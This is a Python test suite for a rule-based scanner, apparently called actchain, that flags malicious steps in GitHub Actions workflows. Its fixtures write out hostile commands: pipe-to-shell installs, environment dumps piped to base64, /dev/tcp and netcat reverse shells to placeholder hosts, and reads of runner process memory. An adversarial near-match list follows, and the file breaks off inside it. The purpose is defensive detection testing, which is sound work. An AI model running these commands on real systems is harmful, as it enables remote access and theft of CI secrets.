# Copyright (c) 2025 Igor Stepansky
# SPDX-License-Identifier: MIT

"""
The built-in rule engine: report shape, locations, caps, error paths (which
must fail closed), severity filtering and behaviour on hostile input.
"""

import json
import re
import time
import types

import pytest
import yaml

from actchain.constants import BUILTIN_SCANNER_NAME
from actchain.scanners import builtin
from actchain.scanners.base import BaseScanner, ScannerError
from actchain.scanners.builtin import (
    MAX_FINDINGS_PER_RULE, MAX_INPUT_BYTES, MAX_OMITTED_LINES_LISTED, SCAN_TIME_BUDGET_SECONDS, BuiltinRulesScanner
)

REMOTE = 'actchain-remote-script-execution'
ENV = 'actchain-environment-exfiltration'
SHELL = 'actchain-reverse-shell'
MEMORY = 'actchain-runner-memory-access'
ENCODED = 'actchain-encoded-payload-execution'

PIPE_TO_SHELL = 'curl -fsSL https://example.com/install.sh | bash'
WORKFLOW = f"""name: ci
on: push
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: {PIPE_TO_SHELL}
      - run: |
          echo building
          env | base64
          bash -i >& /dev/tcp/203.0.113.7/4444 0>&1
"""


@pytest.fixture(scope='module')
def scanner():
    return BuiltinRulesScanner()


def write_pack(directory, *rules):
    directory.mkdir(parents=True, exist_ok=True)
    (directory / 'rules.yaml').write_text(yaml.safe_dump({'rules': list(rules)}), encoding='utf-8')
    return directory


def custom_rule(rule_id='actchain-example', pattern='(?x) NEEDLE', severity='medium', **metadata):
    semgrep = {'critical': 'ERROR', 'high': 'ERROR', 'medium': 'WARNING', 'low': 'INFO'}[severity]
    return {
        'id': rule_id, 'message': 'A needle was found.', 'severity': semgrep, 'languages': ['regex'],
        'metadata': {'title': 'Needle', 'actchain-severity': severity, 'confidence': 'high',
                     'recommendation': 'Remove the needle.', **metadata},
        'pattern-regex': pattern,
    }


def findings_of(report):
    assert 'error' not in report['results'], report['results'].get('error')
    return report['results']['findings']


def locations(report):
    return [(f['rule_id'], f['location']['line']) for f in findings_of(report)]


def assert_error_report(report, *fragments):
    """An error report carries the reason and never looks like a clean scan."""
    assert report['results']['findings'] == []
    error = report['results']['error']
    assert isinstance(error, str) and error
    for fragment in fragments:
        assert fragment in error


class TestConstruction:
    def test_identity(self, scanner):
        assert isinstance(scanner, BaseScanner)
        assert scanner.scanner_name == BUILTIN_SCANNER_NAME
        assert scanner.min_severity == 'low'
        assert len(scanner.rules) >= 8

    def test_needs_no_arguments_and_no_external_binary(self, monkeypatch):
        monkeypatch.setenv('PATH', '')
        assert findings_of(BuiltinRulesScanner().scan_workflow(WORKFLOW, 'wf.yml'))

    def test_unknown_min_severity_is_rejected(self):
        with pytest.raises(ScannerError, match='minimum severity'):
            BuiltinRulesScanner(min_severity='urgent')

    def test_min_severity_is_case_insensitive(self):
        assert BuiltinRulesScanner(min_severity='HIGH').min_severity == 'high'

    def test_broken_rule_pack_fails_construction(self, tmp_path):
        pack = write_pack(tmp_path / 'pack', custom_rule(pattern='NEEDLE.*'))
        with pytest.raises(ScannerError, match='actchain-example'):
            BuiltinRulesScanner(rules_dir=pack)


class TestWorkflowReport:
    def test_report_shape(self, scanner):
        report = scanner.scan_workflow(WORKFLOW, '.github/workflows/ci.yml')
        assert set(report) == {'id', 'path', 'timestamp', 'scanner', 'results'}
        assert report['path'] == '.github/workflows/ci.yml'
        assert report['scanner'] == BUILTIN_SCANNER_NAME
        assert set(report['results']) == {'findings'}

    def test_finding_shape(self, scanner):
        finding = findings_of(scanner.scan_workflow(WORKFLOW, 'wf.yml'))[0]
        assert finding['rule_id'] == REMOTE
        assert finding['severity'] == 'medium'
        assert finding['confidence'] == 'high'
        assert finding['location'] == {'path': 'wf.yml', 'line': 7, 'column': 14}
        for key in ('title', 'description', 'recommendation'):
            assert isinstance(finding[key], str) and finding[key].strip()
        assert finding['references'] and all(ref.startswith('https://') for ref in finding['references'])
        assert 'malicious' not in finding and 'truncated' not in finding
        assert 'finding_id' not in finding and 'source_scanner' not in finding
        json.dumps(finding)

    def test_findings_are_ordered_by_line(self, scanner):
        assert locations(scanner.scan_workflow(WORKFLOW, 'wf.yml')) == [(REMOTE, 7), (ENV, 10), (SHELL, 11)]

    def test_clean_file_has_no_findings_and_no_error(self, scanner):
        report = scanner.scan_workflow('name: ci\non: push\njobs: {}\n', 'wf.yml')
        assert report['results'] == {'findings': []}

    def test_scans_are_deterministic_and_independent(self, scanner):
        first = scanner.scan_workflow(WORKFLOW, 'wf.yml')
        second = scanner.scan_workflow(WORKFLOW, 'wf.yml')
        assert first['results'] == second['results']
        assert first['id'] != second['id']
        first['results']['findings'][0]['references'].append('mutated')
        assert 'mutated' not in scanner.scan_workflow(WORKFLOW, 'wf.yml')['results']['findings'][0]['references']

    def test_bytes_input_is_decoded(self, scanner):
        assert locations(scanner.scan_workflow(WORKFLOW.encode('utf-8'), 'wf.yml')) == [
            (REMOTE, 7), (ENV, 10), (SHELL, 11)]


class TestLocations:
    def test_line_numbers_are_one_based(self, scanner):
        assert locations(scanner.scan_workflow(PIPE_TO_SHELL + '\n', 'wf.yml')) == [(REMOTE, 1)]

    def test_match_on_last_line_without_trailing_newline(self, scanner):
        assert locations(scanner.scan_workflow('a: 1\nb: 2\nrun: ' + PIPE_TO_SHELL, 'wf.yml')) == [(REMOTE, 3)]

    def test_crlf_line_endings(self, scanner):
        text = WORKFLOW.replace('\n', '\r\n')
        assert locations(scanner.scan_workflow(text, 'wf.yml')) == [(REMOTE, 7), (ENV, 10), (SHELL, 11)]

    def test_only_lf_counts_as_a_line_break(self, scanner):
        # Semgrep counts lines the same way; the two engines must agree.
        text = 'a: 1\rb: 2\x0bc: 3\x0cd: 4 e: 5\x85f: 6\n' + PIPE_TO_SHELL + '\n'
        assert locations(scanner.scan_workflow(text, 'wf.yml')) == [(REMOTE, 2)]

    def test_blank_lines_are_counted(self, scanner):
        assert locations(scanner.scan_workflow('\n\n\n\n' + PIPE_TO_SHELL + '\n\n', 'wf.yml')) == [(REMOTE, 5)]

    def test_column_is_a_one_based_utf8_byte_offset(self, scanner):
        ascii_report = scanner.scan_workflow('run: ' + PIPE_TO_SHELL, 'wf.yml')
        assert findings_of(ascii_report)[0]['location']['column'] == 6
        # "é" is two bytes, "✓" three, the emoji four.
        unicode_report = scanner.scan_workflow('x: "é✓\U0001f600" ' + PIPE_TO_SHELL, 'wf.yml')
        assert findings_of(unicode_report)[0]['location']['column'] == 4 + 2 + 3 + 4 + 2 + 1

    def test_several_matches_on_one_line_are_one_finding(self, scanner):
        text = 'run: ' + ' ; '.join([PIPE_TO_SHELL] * 5) + '\n'
        findings = findings_of(scanner.scan_workflow(text, 'wf.yml'))
        assert [(f['rule_id'], f['location']['line'], f['location']['column']) for f in findings] == [(REMOTE, 1, 6)]

    def test_different_rules_on_one_line_are_separate_findings(self, scanner):
        text = 'run: env | base64 ; ' + PIPE_TO_SHELL + ' ; cat /proc/1/mem\n'
        # Reading /proc/<pid>/mem is the malicious rule; the path alone is
        # also what the high memory-reference rule reports.
        assert sorted(locations(scanner.scan_workflow(text, 'wf.yml'))) == sorted(
            [(ENV, 1), (REMOTE, 1), (MEMORY, 1), ('actchain-runner-memory-reference', 1)])

    def test_comment_lines_count(self, scanner):
        text = '# ' + PIPE_TO_SHELL + '\nsteps:\n  - run: |\n      # env | base64\n      true\n'
        assert locations(scanner.scan_workflow(text, 'wf.yml')) == [(REMOTE, 1), (ENV, 4)]

    def test_suppression_comments_are_not_honoured(self, scanner):
        text = (f'run: {PIPE_TO_SHELL} # nosemgrep\n'
                f'# nosemgrep: {ENV}\nrun: env | base64 # zizmor: ignore[all] actchain: ignore noqa\n')
        assert locations(scanner.scan_workflow(text, 'wf.yml')) == [(REMOTE, 1), (ENV, 3)]


class TestMinSeverity:
    @pytest.mark.parametrize('threshold, expected', [
        ('low', [(REMOTE, 7), (ENV, 10), (SHELL, 11)]),
        ('medium', [(REMOTE, 7), (ENV, 10), (SHELL, 11)]),
        ('high', [(ENV, 10), (SHELL, 11)]),
        ('critical', [(SHELL, 11)]),
    ])
    def test_threshold(self, threshold, expected):
        assert locations(BuiltinRulesScanner(min_severity=threshold).scan_workflow(WORKFLOW, 'wf.yml')) == expected

    def test_filtered_rules_still_fail_closed_on_bad_input(self):
        report = BuiltinRulesScanner(min_severity='critical').scan_workflow('', 'wf.yml')
        assert_error_report(report, 'No content')

    def test_low_severity_rules_are_filtered(self, tmp_path):
        pack = write_pack(tmp_path / 'pack', custom_rule(severity='low'))
        assert locations(BuiltinRulesScanner('low', rules_dir=pack).scan_workflow('NEEDLE', 'f')) == [
            ('actchain-example', 1)]
        assert locations(BuiltinRulesScanner('medium', rules_dir=pack).scan_workflow('NEEDLE', 'f')) == []


class TestActionScan:
    def test_uses_raw_content_for_line_numbers(self, scanner):
        raw = "name: a\n\n\n# padding\nruns:\n  using: composite\n  steps:\n    - run: " + PIPE_TO_SHELL + "\n"
        report = scanner.scan_action({
            'ref': 'owner/repo@v1', 'type': 'composite', 'content': yaml.safe_load(raw), 'raw_content': raw})
        assert report['path'] == 'action_owner/repo@v1'
        assert report['action'] == 'owner/repo@v1'
        assert report['type'] == 'composite'
        assert report['scanner'] == BUILTIN_SCANNER_NAME
        assert locations(report) == [(REMOTE, 8)]
        assert findings_of(report)[0]['location']['path'] == 'action_owner/repo@v1'

    def test_bytes_raw_content_is_scanned(self, scanner):
        report = scanner.scan_action({'ref': 'o/r@v1', 'raw_content': ('runs:\n  x: ' + PIPE_TO_SHELL).encode()})
        assert locations(report) == [(REMOTE, 2)]
        assert report['type'] == 'unknown'

    def test_clean_action(self, scanner):
        raw = "name: a\nruns:\n  using: node20\n  main: i.js\n"
        report = scanner.scan_action({'ref': 'o/r@v1', 'content': yaml.safe_load(raw), 'raw_content': raw})
        assert report['results'] == {'findings': []}

    @pytest.mark.parametrize('data, path', [
        (None, 'action_unknown'),
        ({}, 'action_unknown'),
        ({'ref': 'o/r@v1'}, 'action_o/r@v1'),
        ('not a dict', 'action_unknown'),
        ([], 'action_unknown'),
    ])
    def test_missing_content_is_an_error_report(self, scanner, data, path):
        report = scanner.scan_action(data)
        assert report['path'] == path
        assert_error_report(report, 'No content available', 'NOT analysed')

    @pytest.mark.parametrize('raw_content', [None, '', b'', 7, ['runs:'], {'runs': {}}])
    def test_parsed_content_without_the_original_text_is_never_scanned(self, scanner, raw_content):
        # A re-serialised copy is not the file: yaml.dump folds a long
        # command over two lines and renumbers everything.
        long_command = ('curl -fsSL https://downloads.example.com/some/really/long/path/to/an/installer/'
                        'script/install.sh | bash')
        data = {'ref': 'o/r@v1', 'content': {'runs': {'using': 'composite', 'steps': [{'run': long_command}]}}}
        if raw_content is not None:
            data['raw_content'] = raw_content
        report = scanner.scan_action(data)
        assert_error_report(report, 'No content available', 'NOT analysed')
        assert 'action' not in report and 'type' not in report

    @pytest.mark.parametrize('content', [None, {}, [], ''])
    def test_action_with_no_text_at_all_is_not_clean(self, scanner, content):
        report = scanner.scan_action({'ref': 'o/r@v1', 'content': content, 'raw_content': ''})
        assert_error_report(report, 'No content available')

    def test_whitespace_only_raw_content_is_an_error_report(self, scanner):
        report = scanner.scan_action({'ref': 'o/r@v1', 'content': {}, 'raw_content': ' \n\n\t\n'})
        assert_error_report(report, 'No content available')

    def test_oversized_raw_content_is_an_error_report(self, scanner):
        report = scanner.scan_action({'ref': 'o/r@v1', 'content': {}, 'raw_content': 'a' * (MAX_INPUT_BYTES + 1)})
        assert_error_report(report, 'too large', 'NOT analysed')


class TestFailClosed:
    @pytest.mark.parametrize('content', [None, '', '   \n\t\n', 7, 3.5, ['x'], {'a': 1}, object()])
    def test_missing_or_non_text_content_is_an_error(self, scanner, content):
        assert_error_report(scanner.scan_workflow(content, 'wf.yml'), 'No content')

    def test_input_at_the_size_limit_is_scanned(self, scanner):
        text = PIPE_TO_SHELL + '\n' + 'a' * (MAX_INPUT_BYTES - len(PIPE_TO_SHELL) - 1)
        assert len(text) == MAX_INPUT_BYTES
        assert locations(scanner.scan_workflow(text, 'wf.yml')) == [(REMOTE, 1)]

    def test_input_over_the_size_limit_is_an_error_not_a_clean_report(self, scanner):
        text = PIPE_TO_SHELL + '\n' + 'a' * MAX_INPUT_BYTES
        report = scanner.scan_workflow(text, 'wf.yml')
        assert_error_report(report, 'too large', str(MAX_INPUT_BYTES), 'NOT analysed')

    def test_size_limit_is_measured_in_bytes(self, scanner):
        text = 'é' * (MAX_INPUT_BYTES // 2 + 1)
        assert len(text) < MAX_INPUT_BYTES
        assert_error_report(scanner.scan_workflow(text, 'wf.yml'), 'too large')
        assert_error_report(scanner.scan_workflow(text.encode('utf-8'), 'wf.yml'), 'too large')

    def test_exceeding_the_time_budget_is_an_error(self, scanner, monkeypatch):
        monkeypatch.setattr(builtin, 'SCAN_TIME_BUDGET_SECONDS', -1.0)
        assert_error_report(scanner.scan_workflow(WORKFLOW, 'wf.yml'), 'NOT fully analysed')
        # Also when nothing matches: the budget covers the whole file.
        assert_error_report(scanner.scan_workflow('name: ci\n', 'wf.yml'), 'NOT fully analysed')

    def test_findings_made_before_the_budget_ran_out_are_kept_next_to_the_error(self, tmp_path, monkeypatch):
        pack = write_pack(tmp_path / 'pack', custom_rule('actchain-a-first', '(?x) NEEDLE'),
                          custom_rule('actchain-b-second', '(?x) HAY'))
        scanner = BuiltinRulesScanner(rules_dir=pack)
        # The clock jumps past the budget once the first rule has finished.
        ticks = iter([0.0])
        monkeypatch.setattr(builtin, 'time', types.SimpleNamespace(monotonic=lambda: next(ticks, 1e6)))
        results = scanner.scan_workflow('NEEDLE\nHAY\n', 'wf.yml')['results']
        assert 'NOT fully analysed' in results['error']
        assert [(f['rule_id'], f['location']['line']) for f in results['findings']] == [('actchain-a-first', 1)]

    def test_rule_that_produces_an_empty_match_is_an_error(self, tmp_path):
        pack = write_pack(tmp_path / 'pack', custom_rule(pattern='(?x) (?=NEEDLE)'))
        scanner = BuiltinRulesScanner(rules_dir=pack)
        assert_error_report(scanner.scan_workflow('a NEEDLE', 'wf.yml'), 'empty match')
        assert scanner.scan_workflow('nothing here', 'wf.yml')['results'] == {'findings': []}

    def test_unexpected_exception_becomes_an_error_report(self, scanner, monkeypatch):
        def boom(self, content, path):
            raise RuntimeError('internal failure')
        monkeypatch.setattr(BuiltinRulesScanner, '_scan_text', boom)
        assert_error_report(scanner.scan_workflow(WORKFLOW, 'wf.yml'), 'internal failure')
        assert_error_report(scanner.scan_action({'ref': 'o/r@v1', 'raw_content': 'runs: {}\n'}), 'internal failure')


class TestFindingCap:
    def test_findings_per_rule_are_capped_and_the_cut_is_stated(self, scanner):
        lines = [f'- run: {PIPE_TO_SHELL}' for _ in range(MAX_FINDINGS_PER_RULE + 75)]
        text = '\n'.join(lines) + '\n- run: env | base64\n'
        findings = findings_of(scanner.scan_workflow(text, 'wf.yml'))
        remote = [f for f in findings if f['rule_id'] == REMOTE]
        assert [f['location']['line'] for f in remote] == list(range(1, MAX_FINDINGS_PER_RULE + 1))
        assert all('truncated' not in f for f in remote[:-1])
        assert remote[-1]['truncated'] is True
        assert remote[-1]['omitted_matches'] == {
            'count': 75, 'lines': list(range(MAX_FINDINGS_PER_RULE + 1, MAX_FINDINGS_PER_RULE + 76))}
        assert f'only the first {MAX_FINDINGS_PER_RULE} lines this rule matched are listed' in remote[-1]['description']
        assert '75 further line(s)' in remote[-1]['description']
        assert remote[0]['description'] in remote[-1]['description']
        json.dumps(remote[-1])
        # The cap is per rule: a later match of another rule is still found.
        assert [(f['rule_id'], f['location']['line']) for f in findings if f['rule_id'] == ENV] == [
            (ENV, MAX_FINDINGS_PER_RULE + 76)]

    def test_a_match_hidden_behind_decoys_is_still_counted_and_located(self, scanner):
        # The whole file is matched even though only the first lines are listed.
        decoys = ''.join(f'# bash -i >& /dev/tcp/192.0.2.1/{port} 0>&1\n' for port in range(30))
        findings = findings_of(scanner.scan_workflow(decoys + 'run: nc -e /bin/sh evil.example 1\n', 'wf.yml'))
        assert [f['location']['line'] for f in findings] == list(range(1, MAX_FINDINGS_PER_RULE + 1))
        assert {f['rule_id'] for f in findings} == {SHELL}
        assert findings[-1]['truncated'] is True
        assert findings[-1]['omitted_matches'] == {'count': 6, 'lines': [26, 27, 28, 29, 30, 31]}
        assert '31' in findings[-1]['description']

    def test_omitted_line_numbers_are_bounded_but_the_count_is_exact(self, scanner):
        extra = MAX_OMITTED_LINES_LISTED + 40
        text = '\n'.join(f'- run: {PIPE_TO_SHELL}' for _ in range(MAX_FINDINGS_PER_RULE + extra)) + '\n'
        last = findings_of(scanner.scan_workflow(text, 'wf.yml'))[-1]
        assert last['omitted_matches']['count'] == extra
        assert last['omitted_matches']['lines'] == list(
            range(MAX_FINDINGS_PER_RULE + 1, MAX_FINDINGS_PER_RULE + 1 + MAX_OMITTED_LINES_LISTED))
        assert 'and 40 more' in last['description']

    def test_exactly_the_cap_is_not_marked_truncated(self, scanner):
        text = '\n'.join(f'- run: {PIPE_TO_SHELL}' for _ in range(MAX_FINDINGS_PER_RULE)) + '\n'
        findings = findings_of(scanner.scan_workflow(text, 'wf.yml'))
        assert len(findings) == MAX_FINDINGS_PER_RULE
        assert all('truncated' not in f for f in findings)
        assert all('NOTE' not in f['description'] for f in findings)

    def test_matches_on_one_line_do_not_consume_the_cap(self, scanner):
        text = 'x: ' + ' ; '.join([PIPE_TO_SHELL] * 200) + '\ny: ' + PIPE_TO_SHELL + '\n'
        findings = findings_of(scanner.scan_workflow(text, 'wf.yml'))
        assert [(f['rule_id'], f['location']['line']) for f in findings] == [(REMOTE, 1), (REMOTE, 2)]
        assert all('truncated' not in f for f in findings)

    def test_truncation_note_does_not_leak_into_later_scans(self, scanner):
        text = '\n'.join(f'- run: {PIPE_TO_SHELL}' for _ in range(MAX_FINDINGS_PER_RULE + 1)) + '\n'
        scanner.scan_workflow(text, 'wf.yml')
        finding = findings_of(scanner.scan_workflow(PIPE_TO_SHELL, 'wf.yml'))[0]
        assert 'NOTE' not in finding['description'] and 'truncated' not in finding


class TestMaliciousFlag:
    def test_flagged_rule_marks_its_findings(self, tmp_path):
        pack = write_pack(
            tmp_path / 'pack',
            custom_rule('actchain-bad', '(?x) NEEDLE', 'critical', malicious=True),
            custom_rule('actchain-meh', '(?x) HAY', 'medium'),
            custom_rule('actchain-explicitly-not', '(?x) STRAW', 'high', malicious=False))
        findings = findings_of(BuiltinRulesScanner(rules_dir=pack).scan_workflow('NEEDLE\nHAY\nSTRAW\n', 'wf.yml'))
        by_rule = {f['rule_id']: f for f in findings}
        assert by_rule['actchain-bad']['malicious'] is True
        assert 'malicious' not in by_rule['actchain-meh']
        assert 'malicious' not in by_rule['actchain-explicitly-not']

    def test_only_the_narrow_memory_rule_is_flagged_in_the_bundled_pack(self, scanner):
        assert [rule.rule_id for rule in scanner.rules if rule.malicious] == [MEMORY]
        text = 'run: sudo cat /proc/$PID/mem\nrun: pgrep -f Runner.Worker\nrun: bash -i >& /dev/tcp/192.0.2.1/1 0>&1\n'
        by_rule = {f['rule_id']: f for f in findings_of(scanner.scan_workflow(text, 'wf.yml'))}
        assert by_rule[MEMORY]['malicious'] is True and by_rule[MEMORY]['severity'] == 'critical'
        assert by_rule['actchain-runner-process-inspection']['severity'] == 'medium'
        # The same line also names the path: high, blocking, not flagged.
        assert by_rule['actchain-runner-memory-reference']['severity'] == 'high'
        assert 'malicious' not in by_rule['actchain-runner-memory-reference']
        assert [rule_id for rule_id, finding in by_rule.items() if finding.get('malicious')] == [MEMORY]

    def test_no_bundled_finding_is_flagged_unless_its_rule_says_so(self, scanner):
        flagged = {rule.rule_id for rule in scanner.rules if rule.malicious}
        for finding in findings_of(scanner.scan_workflow(WORKFLOW, 'wf.yml')):
            assert bool(finding.get('malicious')) == (finding['rule_id'] in flagged)


class TestHostileInput:
    HOSTILE = '\x1b[31m\x1b]0;owned\x07‮​\x00\x7f SECRET-MARKER-9f3a'

    def test_findings_never_quote_the_scanned_text(self, scanner):
        text = f'run: {PIPE_TO_SHELL} # {self.HOSTILE}\nrun: "{self.HOSTILE}" && env | base64\n'
        report = scanner.scan_workflow(text, 'wf.yml')
        assert locations(report) == [(REMOTE, 1), (ENV, 2)]
        serialized = json.dumps(report['results'], ensure_ascii=False)
        assert 'SECRET-MARKER' not in serialized and 'example.com' not in serialized
        for char in ('\x1b', '\x07', '‮', '​', '\x00', '\x7f'):
            assert char not in serialized
        assert '\\u001b' not in json.dumps(report['results'])

    def test_error_messages_do_not_quote_the_scanned_text(self, scanner):
        report = scanner.scan_workflow(self.HOSTILE * (MAX_INPUT_BYTES // len(self.HOSTILE) + 1), 'wf.yml')
        assert_error_report(report, 'too large')
        assert 'SECRET-MARKER' not in report['results']['error'] and '\x1b' not in report['results']['error']

    @pytest.mark.parametrize('text', [
        '\x00' * 1000 + PIPE_TO_SHELL,
        '𐏿 lone surrogates ' + PIPE_TO_SHELL,
        '﻿' + PIPE_TO_SHELL,
        '‮' + PIPE_TO_SHELL,
        '{[(' * 5000 + PIPE_TO_SHELL,
        '&a [*a, *a, *a]\n' * 100 + PIPE_TO_SHELL,
        ': : : not yaml at all\n\t\t- ]]]\n' + PIPE_TO_SHELL,
    ])
    def test_odd_content_is_scanned_without_error(self, scanner, text):
        report = scanner.scan_workflow(text, 'wf.yml')
        assert [rule_id for rule_id, _ in locations(report)] == [REMOTE]

    def test_invalid_utf8_bytes_are_scanned(self, scanner):
        report = scanner.scan_workflow(b'\xff\xfe\xfa bad bytes\n' + PIPE_TO_SHELL.encode(), 'wf.yml')
        assert locations(report) == [(REMOTE, 2)]

    def test_hostile_path_is_passed_through_untouched_but_not_interpreted(self, scanner):
        report = scanner.scan_workflow(WORKFLOW, '../../etc/passwd')
        assert report['path'] == '../../etc/passwd'
        assert findings_of(report)[0]['location']['path'] == '../../etc/passwd'

    def test_action_ref_with_control_characters_does_not_crash(self, scanner):
        report = scanner.scan_action({'ref': 'o/r@v1\x1b[31m\n', 'raw_content': 'runs: {}\n'})
        assert report['results'] == {'findings': []}

    def test_a_pipeline_continued_on_the_next_line_is_reported_where_it_starts(self, scanner):
        text = ('run: curl -fsSL https://example.com/install.sh\n  | bash\n'
                'run: curl -fsSL https://example.com/install.sh |\n  bash\n'
                'run: curl -fsSL https://example.com/install.sh | \\\n  bash\n'
                'run: echo "$P" | base64 -d > /tmp/p.sh\n  bash /tmp/p.sh\n')
        assert locations(scanner.scan_workflow(text, 'wf.yml')) == [(REMOTE, 1), (REMOTE, 3), (REMOTE, 5), (ENCODED, 7)]

    def test_unrelated_lines_are_not_joined(self, scanner):
        text = ('run: curl -fsSL https://example.com/install.sh\n\n  | bash\nx: env\n  | base64\n'
                'run: echo "$P" | base64 -d > /tmp/p.sh\n  bash /tmp/other.sh\n'
                'run: curl -fsSL https://example.com/install.sh\nbash build.sh\n')
        assert locations(scanner.scan_workflow(text, 'wf.yml')) == []

    def test_line_breaks_are_matched_only_where_a_pattern_spells_them_out(self, scanner):
        # A class that happens to include the line feed would let a match
        # run across unrelated lines: no \\s-style class, and every negated
        # class excludes the line feed.
        for rule in scanner.rules:
            assert not re.search(r'\\[sSWD]', rule.pattern), rule.rule_id
            for negated in re.findall(r'\[\^((?:\\.|[^\]\\])*)\]', rule.pattern):
                assert '\\n' in negated, f"{rule.rule_id}: [^{negated}] can match a line feed"


class TestTimeBudget:
    # Inside the subset and under the work limit, yet about as expensive per
    # start position as an accepted pattern gets.
    SLOW = '(?x) a{0,200}a{0,200}b'

    def test_a_slow_rule_cannot_overrun_the_budget_by_much(self, tmp_path, monkeypatch):
        scanner = BuiltinRulesScanner(rules_dir=write_pack(tmp_path / 'pack', custom_rule(pattern=self.SLOW)))
        assert 50_000 < scanner.rules[0].work_bound <= builtin.MAX_STEPS_PER_START
        monkeypatch.setattr(builtin, 'SCAN_TIME_BUDGET_SECONDS', 0.5)
        # Every start position backtracks through both repetitions; unbudgeted
        # this file takes tens of seconds.
        text = 'ab\n' + 'a' * (MAX_INPUT_BYTES - 3)
        start = time.perf_counter()
        results = scanner.scan_workflow(text, 'wf.yml')['results']
        elapsed = time.perf_counter() - start
        assert 'NOT fully analysed' in results['error']
        assert [(f['rule_id'], f['location']['line']) for f in results['findings']] == [('actchain-example', 1)]
        assert elapsed < 10.0, f"budget of 0.5s overrun: {elapsed:.1f}s"

    def test_the_budget_is_checked_between_chunks_of_one_rule(self, tmp_path, monkeypatch):
        scanner = BuiltinRulesScanner(rules_dir=write_pack(tmp_path / 'pack', custom_rule(pattern=self.SLOW)))
        calls = []

        def clock():
            calls.append(None)
            return 0.0
        monkeypatch.setattr(builtin, 'time', types.SimpleNamespace(monotonic=clock))
        text = 'a' * 30_000
        assert scanner.scan_workflow(text, 'wf.yml')['results'] == {'findings': []}
        chunk = builtin._STEPS_PER_CHUNK // scanner.rules[0].work_bound
        assert builtin._MIN_CHUNK <= chunk < len(text) // 10
        assert len(calls) >= len(text) // chunk

    def test_chunk_size_follows_the_work_bound(self, scanner):
        for rule in scanner.rules:
            chunk = max(builtin._MIN_CHUNK, min(builtin._MAX_CHUNK, builtin._STEPS_PER_CHUNK // rule.work_bound))
            assert chunk * rule.work_bound <= max(builtin._STEPS_PER_CHUNK, builtin._MIN_CHUNK * rule.work_bound)
            assert 0 < rule.work_bound <= builtin.MAX_STEPS_PER_START
            assert 0 < rule.reach < 4096

    @pytest.mark.parametrize('chunk', [1, 7, 64])
    def test_chunking_does_not_change_the_result(self, scanner, monkeypatch, chunk):
        text = (WORKFLOW * 6
                + 'run: curl -fsSL https://example.com/install.sh |\n  bash\n'
                + 'run: echo "$P" | base64 -d > /tmp/p.sh\n  echo next\n  bash /tmp/p.sh\n'
                + 'x: "é✓" && env | base64 ; cat /proc/1/mem\n' + PIPE_TO_SHELL)
        expected = scanner.scan_workflow(text, 'wf.yml')['results']
        assert 'error' not in expected and len(expected['findings']) > 20
        monkeypatch.setattr(builtin, '_MIN_CHUNK', chunk)
        monkeypatch.setattr(builtin, '_MAX_CHUNK', chunk)
        assert scanner.scan_workflow(text, 'wf.yml')['results'] == expected


def _filled(unit, separator=''):
    count = (MAX_INPUT_BYTES - 64) // (len(unit) + len(separator))
    return separator.join([unit] * count)


# Shapes chosen to maximise backtracking: the longest possible input made of
# one line, or of tens of thousands of lines, each a prefix of something a
# rule looks for.
ADVERSARIAL = {
    'one-long-line': _filled('a'),
    'spaces': 'x' + _filled(' '),
    'tabs-and-spaces': 'x' + _filled('\t '),
    'pipes': _filled('| '),
    'curl-prefixes': _filled('curl '),
    'curl-upload-prefixes': _filled('curl -d '),
    'curl-ip-prefixes': _filled('curl -X POST http://1.2.3.'),
    'base64-pipes': _filled('| base64 '),
    'base64-decode-pipes': _filled('base64 -d | '),
    'eval-prefixes': _filled('eval('),
    'exec-prefixes': _filled('exec('),
    'command-substitutions': _filled('eval "$('),
    'process-substitutions': _filled('bash <('),
    'proc-paths': _filled('/proc/1/'),
    'runner-mentions': _filled('grep Runner.Worke '),
    'git-config-prefixes': _filled('git config a extraheader x '),
    'env-pipes': _filled('env | a | b | '),
    'socket-mentions': _filled('socket '),
    'hex-escapes': _filled('\\x41'),
    'hex-escape-runs': _filled('bash -c ' + '\\x41' * 7 + ' '),
    'netcat-prefixes': _filled('nc x -'),
    'mkfifo-prefixes': _filled('mkfifo a | sh -i '),
    'powershell-prefixes': _filled('pwsh -e '),
    'chr-calls': _filled('chr(1)'),
    'obfuscator-names': _filled('_0x1234 '),
    'credential-readers': _filled('cat a '),
    'dev-tcp-prefixes': _filled('/dev/tcp/aaaa '),
    'near-match-lines': _filled('curl -fsSL https://example.com/install.sh | bas', '\n'),
    'near-match-one-line': _filled('curl -fsSL https://example.com/install.sh | bas '),
    'near-reverse-shell-lines': _filled('bash -i >& /dev/tc', '\n'),
    'near-env-exfil-lines': _filled('printenv | base64 -w0 | cur', '\n'),
    'near-readback-lines': _filled('git config --get-all http.https://github.com/.extraheade', '\n'),
    'near-memory-lines': _filled('sudo cat /proc/$PID/map', '\n'),
    'decode-to-file-lines': _filled('base64 -d > /tmp/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa', '\n'),
    'decode-to-file-one-line': _filled('base64 -d > aa && '),
    'decode-option-prefixes': _filled('base64 -a -b '),
    'ifs-prefixes': _filled('a${IFS'),
    'brace-prefixes': _filled('{curl,-'),
    'credential-fill-prefixes': _filled('; git credential fil'),
    'host-prefixes': _filled('WEBHOOK.SIT '),
    'pipe-line-breaks': _filled('curl a |', '\n'),
    'process-names': _filled('Runner.Worke '),
    'isSecret-searches': _filled('grep isSecre '),
    'powershell-options': _filled('pwsh -a -encodedcomman '),
    'proc-substitutions': _filled('/proc/$(a'),
    # The alternatives that are anchored at the start of a line (a read of
    # /proc/<pid>/mem) or continue on later lines (assignment, then open).
    'memory-read-lines': _filled('cat ' * 40 + 'x /proc/$P/me', '\n'),
    'memory-read-verbs-lines': _filled('cat ' * 64, '\n'),
    'memory-read-one-line': _filled('cat /proc/1/me '),
    'memory-open-lines': _filled('open(' * 30 + '"/proc", p, "me', '\n'),
    'memory-assign-lines': _filled('m = f"/proc/{p}/mem" open(', '\n'),
    'memory-assign-open-lines': _filled('m = f"/proc/{p}/mem"\n' + 'open(m ' * 20, '\n'),
    'isSecret-expression-lines': _filled('.*","isSecret":true ', '\n'),
    'isSecret-expression-prefix-lines': _filled('.*","isSecret":tru ' * 14 + 'e', '\n'),
    'isSecret-echo-lines': _filled('echo ' + 'isSecre ' * 24, '\n'),
    # actchain-runner-memory-reference: a mention far into a line, a comment
    # line, gcore next to the runner process, and a path in two parts.
    'memory-mention-lines': _filled('/proc/$P/me ' * 24 + 'x', '\n'),
    'memory-mention-one-line': _filled('/proc/$P/me '),
    'memory-comment-lines': _filled('# ' + '/proc/$P/me ' * 24, '\n'),
